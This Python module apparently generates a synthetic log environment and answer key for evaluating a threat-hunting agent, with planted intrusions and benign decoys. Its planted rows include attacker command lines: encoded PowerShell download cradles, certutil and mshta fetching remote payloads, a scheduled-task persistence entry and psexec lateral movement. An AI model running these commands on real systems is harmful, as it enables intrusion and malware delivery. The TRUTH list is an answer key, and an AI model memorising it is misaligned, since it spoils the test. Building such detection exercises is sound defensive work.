"""Synthetic fictional environment: 14 hosts, 12 users, three log sources in SQLite.

The generator plants 12 true intrusion artefacts and 7 benign look-alikes. The agent
code never imports TRUTH or DECOYS; only evaluate.py does.
"""

from __future__ import annotations

import random
import sqlite3
import threading
from dataclasses import dataclass
from datetime import UTC, datetime

START = int(datetime(2026, 3, 10, 0, 0, tzinfo=UTC).timestamp())
DAY = 86400

HOSTS = [f"WS-{i:02d}" for i in range(1, 13)] + ["SRV-FILE", "SRV-DB", "SRV-DEPLOY", "SRV-BACKUP", "VPN-GW", "DC-01"]
OUT_OF_SCOPE_HOSTS = ["PAY-DB-01", "EXEC-LT-01", "HR-SRV-02"]
SOURCES = ("endpoint", "identity", "network")
USER_HOST = {
    "ktaylor": "WS-01", "jsmith": "WS-02", "bokafor": "WS-03", "dpatel": "WS-04",
    "lnguyen": "WS-05", "sgarcia": "WS-06", "mchen": "WS-07", "ahassan": "WS-08",
    "rwong": "WS-09", "pkumar": "WS-10", "tlee": "WS-11", "nrossi": "WS-12",
}
GEO = {
    "US-NYC": (40.7, -74.0), "US-SFO": (37.8, -122.4), "DE-BER": (52.5, 13.4),
    "RO-BUC": (44.4, 26.1), "SG-SIN": (1.35, 103.8),
}
HOME_GEO = {u: ("US-NYC" if i % 2 else "US-SFO") for i, u in enumerate(USER_HOST)}


@dataclass(frozen=True)
class Truth:
    hunt: str
    entity: str
    note: str


TRUTH = [
    Truth("H1", "WS-07", "Word spawned encoded PowerShell"),
    Truth("H1", "WS-11", "Excel spawned encoded PowerShell"),
    Truth("H2", "185.220.101.44", "Password spray source"),
    Truth("H2", "dpatel", "Account that succeeded from the spray source"),
    Truth("H3", "dpatel", "Login from a second country 40 minutes later"),
    Truth("H4", "WS-07", "60-second beacon to a rare domain"),
    Truth("H4", "WS-03", "5-minute beacon to a rare domain"),
    Truth("H5", "WS-11", "certutil downloads a payload from a URL"),
    Truth("H5", "WS-03", "mshta runs a remote script"),
    Truth("H6", "SRV-FILE", "psexec service installed from WS-07"),
    Truth("H6", "SRV-DB", "psexec service installed from WS-11"),
    Truth("H7", "WS-07", "Scheduled task launching from AppData"),
]
DECOYS = [
    Truth("H1", "SRV-DEPLOY", "Software-deployment agent runs encoded PowerShell on a schedule"),
    Truth("H2", "rwong", "User locked out by mistyping own password"),
    Truth("H3", "lnguyen", "VPN login from a second country 12 hours later"),
    Truth("H4", "update.vendor-mon.net", "Monitoring agent check-in on every host"),
    Truth("H5", "WS-02", "certutil -hashfile on a local file"),
    Truth("H6", "SRV-BACKUP", "Nightly backup connects to every host on 445"),
    Truth("H7", "SRV-DEPLOY", "Deployment agent registers a task under Program Files"),
]

_COMMON_DOMAINS = ["office.com", "github.com", "slack.com", "microsoft.com", "zoom.us"]
_BENIGN_PROCS = [
    ("explorer.exe", "chrome.exe", "chrome.exe --profile-directory=Default"),
    ("outlook.exe", "chrome.exe", "chrome.exe https://intranet/wiki"),
    ("teams.exe", "teams.exe", "teams.exe --type=renderer"),
    ("services.exe", "svchost.exe", "svchost.exe -k netsvcs"),
    ("explorer.exe", "powershell.exe", "powershell.exe -NoProfile -Command Get-Process"),
    ("cmd.exe", "ping.exe", "ping.exe 10.0.0.1"),
    ("excel.exe", "splwow64.exe", "splwow64.exe 8192"),
    ("explorer.exe", "notepad.exe", "notepad.exe notes.txt"),
]


def _iso(t: int) -> str:
    return datetime.fromtimestamp(t, UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


class Builder:
    def __init__(self) -> None:
        self.endpoint: list[tuple] = []
        self.identity: list[tuple] = []
        self.network: list[tuple] = []

    def ep(self, t, host, user, parent, image, cmd, signed=1) -> str:
        eid = f"E-{len(self.endpoint) + 1:05d}"
        self.endpoint.append((eid, _iso(t), t, host, user, parent, image, cmd, signed))
        return eid

    def idn(self, t, user, src_ip, geo, host, result, logon="interactive") -> str:
        iid = f"I-{len(self.identity) + 1:05d}"
        self.identity.append((iid, _iso(t), t, user, src_ip, geo, host, result, logon))
        return iid

    def net(self, t, host, dst, port, sent, proto="tcp") -> str:
        nid = f"N-{len(self.network) + 1:05d}"
        self.network.append((nid, _iso(t), t, host, dst, port, sent, proto))
        return nid


def build_rows() -> Builder:
    r = random.Random(7)
    b = Builder()
    for host in HOSTS:
        user = next((u for u, h in USER_HOST.items() if h == host), "SYSTEM")
        for d in range(3):
            for _ in range(14):
                t = START + d * DAY + r.randint(6 * 3600, 20 * 3600)
                p, i, c = r.choice(_BENIGN_PROCS)
                b.ep(t, host, user, p, i, c)
            for _ in range(20):
                t = START + d * DAY + r.randint(6 * 3600, 20 * 3600)
                b.net(t, host, r.choice(_COMMON_DOMAINS), 443, r.randint(300, 9000))
    for user, host in USER_HOST.items():
        for d in range(3):
            t = START + d * DAY + 8 * 3600 + r.randint(0, 3000)
            if r.random() < 0.3:
                b.idn(t - 40, user, f"10.0.1.{r.randint(10, 90)}", HOME_GEO[user], host, "failure")
            b.idn(t, user, f"10.0.1.{r.randint(10, 90)}", HOME_GEO[user], host, "success")
    for host in HOSTS:
        t = START + 6 * 3600
        while t < START + 12 * 3600:
            b.net(t + r.randint(-20, 20), host, "update.vendor-mon.net", 443, 220)
            t += 300

    d1 = START + DAY
    office = "WINWORD.EXE"
    enc = "powershell.exe -NoP -W Hidden -enc "
    b.ep(d1 + 9 * 3600 + 120, "WS-07", "mchen", office, "powershell.exe", enc + "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAA==")
    b.ep(d1 + 11 * 3600 + 300, "WS-11", "tlee", "EXCEL.EXE", "powershell.exe", enc + "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMA")
    for k in range(40):
        b.ep(START + k * 6300, "SRV-DEPLOY", "svc_deploy", "ccmexec.exe", "powershell.exe",
             enc + "RwBlAHQALQBXAG0AaQBPAGIAagBlAGMAdAAgAFcAaQBuADMAMgBfAFAAcgBvAGMAZQBzAHMA")

    spray_ip = "185.220.101.44"
    t = d1 + 2 * 3600
    for u in [x for x in USER_HOST if x != "dpatel"][:8]:
        b.idn(t, u, spray_ip, "RO-BUC", "VPN-GW", "failure", "vpn")
        t += 7
    b.idn(t, "dpatel", spray_ip, "RO-BUC", "VPN-GW", "success", "vpn")
    b.idn(d1 + 8 * 3600, "dpatel", "10.0.1.44", "US-SFO", "WS-04", "success")
    b.idn(d1 + 8 * 3600 + 2400, "dpatel", "91.214.124.10", "RO-BUC", "VPN-GW", "success", "vpn")
    for k in range(10):
        b.idn(d1 + 13 * 3600 + k * 25, "rwong", "10.0.1.77", HOME_GEO["rwong"], "WS-09", "failure")
    b.idn(d1 + 13 * 3600 + 400, "rwong", "10.0.1.77", HOME_GEO["rwong"], "WS-09", "success")
    b.idn(d1 + 9 * 3600, "lnguyen", "73.15.2.9", HOME_GEO["lnguyen"], "VPN-GW", "success", "vpn")
    b.idn(d1 + 21 * 3600, "lnguyen", "84.3.2.1", "DE-BER", "VPN-GW", "success", "vpn")

    for k in range(240):
        b.net(d1 + 9 * 3600 + 180 + k * 60 + r.randint(-6, 6), "WS-07", "cdn-update.xyz", 443, 512)
    for k in range(30):
        b.net(d1 + 12 * 3600 + k * 300 + r.randint(-20, 20), "WS-03", "static-sync.top", 443, 400)

    b.ep(d1 + 11 * 3600 + 420, "WS-11", "tlee", "powershell.exe", "certutil.exe",
         "certutil.exe -urlcache -split -f http://203.0.113.50/p.bin C:\\Users\\tlee\\AppData\\p.bin")
    b.net(d1 + 11 * 3600 + 425, "WS-11", "203.0.113.50", 80, 140)
    b.ep(d1 + 12 * 3600 + 30, "WS-03", "bokafor", "outlook.exe", "mshta.exe",
         "mshta.exe http://static-sync.top/a.hta")
    b.ep(d1 + 15 * 3600, "WS-02", "jsmith", "cmd.exe", "certutil.exe", "certutil.exe -hashfile C:\\tmp\\report.pdf SHA256")

    for host_src, tgt, t0 in (("WS-07", "SRV-FILE", d1 + 10 * 3600), ("WS-11", "SRV-DB", d1 + 12 * 3600)):
        b.net(t0, host_src, tgt, 445, 9000)
        b.idn(t0 + 3, "tlee" if host_src == "WS-11" else "mchen", f"10.0.1.{host_src[-2:]}", HOME_GEO["tlee" if host_src == "WS-11" else "mchen"], tgt, "success", "network")
        b.ep(t0 + 8, tgt, "SYSTEM", "services.exe", "PSEXESVC.exe", "PSEXESVC.exe")
    for d in range(2):
        for tgt in [h for h in HOSTS if h != "SRV-BACKUP"]:
            b.net(START + d * DAY + 2 * 3600 + r.randint(0, 600), "SRV-BACKUP", tgt, 445, 80000)

    b.ep(d1 + 9 * 3600 + 600, "WS-07", "mchen", "powershell.exe", "schtasks.exe",
         "schtasks.exe /create /tn Updater /tr C:\\Users\\mchen\\AppData\\Roaming\\u.exe /sc onlogon")
    b.ep(START + 5000, "SRV-DEPLOY", "svc_deploy", "ccmexec.exe", "schtasks.exe",
         "schtasks.exe /create /tn AgentRefresh /tr \"C:\\Program Files\\Agent\\refresh.exe\" /sc daily")
    return b


_SCHEMA = {
    "endpoint": "id TEXT PRIMARY KEY, ts TEXT, t INTEGER, host TEXT, user TEXT, parent TEXT, image TEXT, cmdline TEXT, signed INTEGER",
    "identity": "id TEXT PRIMARY KEY, ts TEXT, t INTEGER, user TEXT, src_ip TEXT, geo TEXT, host TEXT, result TEXT, logon TEXT",
    "network": "id TEXT PRIMARY KEY, ts TEXT, t INTEGER, host TEXT, dst TEXT, port INTEGER, bytes INTEGER, proto TEXT",
}


class Store:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.conn = sqlite3.connect(":memory:", check_same_thread=False)
        self.conn.row_factory = sqlite3.Row
        b = build_rows()
        for name, ddl in _SCHEMA.items():
            self.conn.execute(f"CREATE TABLE {name} ({ddl})")
            rows = getattr(b, name)
            self.conn.executemany(f"INSERT INTO {name} VALUES ({','.join('?' * len(rows[0]))})", rows)
        self.conn.execute("PRAGMA query_only = 1")

    def counts(self) -> dict[str, int]:
        with self.lock:
            return {n: self.conn.execute(f"SELECT COUNT(*) FROM {n}").fetchone()[0] for n in _SCHEMA}


_store: Store | None = None


def store() -> Store:
    global _store
    if _store is None:
        _store = Store()
    return _store
